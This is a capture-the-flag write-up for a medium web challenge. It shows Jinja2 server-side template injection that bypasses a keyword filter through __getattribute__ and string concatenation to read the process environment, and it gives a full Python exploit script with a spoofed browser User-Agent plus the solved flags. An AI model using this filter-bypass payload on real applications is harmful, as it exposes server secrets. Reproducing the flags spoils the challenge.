---
title: "Delos Console"
ctf: "L3m0nCTF"
date: 2026-11-28
category: web
difficulty: medium
points: 217
flag_format: "L3m0n{...}"
author: "novacreme"
---

# Delos Console

## Summary

The incident-report template is rendered by Jinja2 without sanitization. A policy filter blocks the obvious SSTI gadgets (`attr`, `__mro__`, `__globals__`, `os`, `environ`), but `__getattribute__` plus Jinja string concatenation bypasses it and exposes the process environment, where the real flag lives.

## Solution

### Step 1: Confirm SSTI and identify the decoys

The form posts `{ "template": "..." }` to `POST /generate`. `{{7*7}}` returns `49`, proving server-side template evaluation.

Two fake flags are planted:

- `L3m0n{a8e6e4a65b5cceae552539429ec1d0d1}` in an HTML comment labelled as a build-time fixture.
- `L3m0n{3e75431b325f3c5f5a7c0d071a91002c}` in `config.SECRET_KEY` (reachable via `{{ config }}`).

Neither is accepted. The real flag is in the server environment (`FLAG`).

### Step 2: Bypass the pattern filter

Direct gadgets are rejected with `template rejected: forbidden pattern detected`, and the `|attr` filter silently yields an empty string. `__getattribute__` is not blocked, and splitting forbidden words with Jinja's `~` concatenation avoids substring matching:

```python
import json
import urllib.request

url = "https://9725183ab31440a309583a56488b4a5d.l3m0nctf.xyz/generate"
template = (
    "{{ lipsum.__getattribute__('__glo'~'bals__')"
    "['o'~'s']['en'~'viron']['FLAG'] }}"
)
payload = json.dumps({"template": template}).encode()
req = urllib.request.Request(
    url,
    data=payload,
    headers={
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    },
)
print(json.loads(urllib.request.urlopen(req, timeout=20).read())["report"])
# L3m0n{9e8ea4004173a922a6b7b4df60806d53}
```

Note: the report engine imposes a 120-second cooldown after a burst of submissions, and Cloudflare rejects requests with a non-browser User-Agent (error 1010).

## Flag

```
L3m0n{9e8ea4004173a922a6b7b4df60806d53}
```
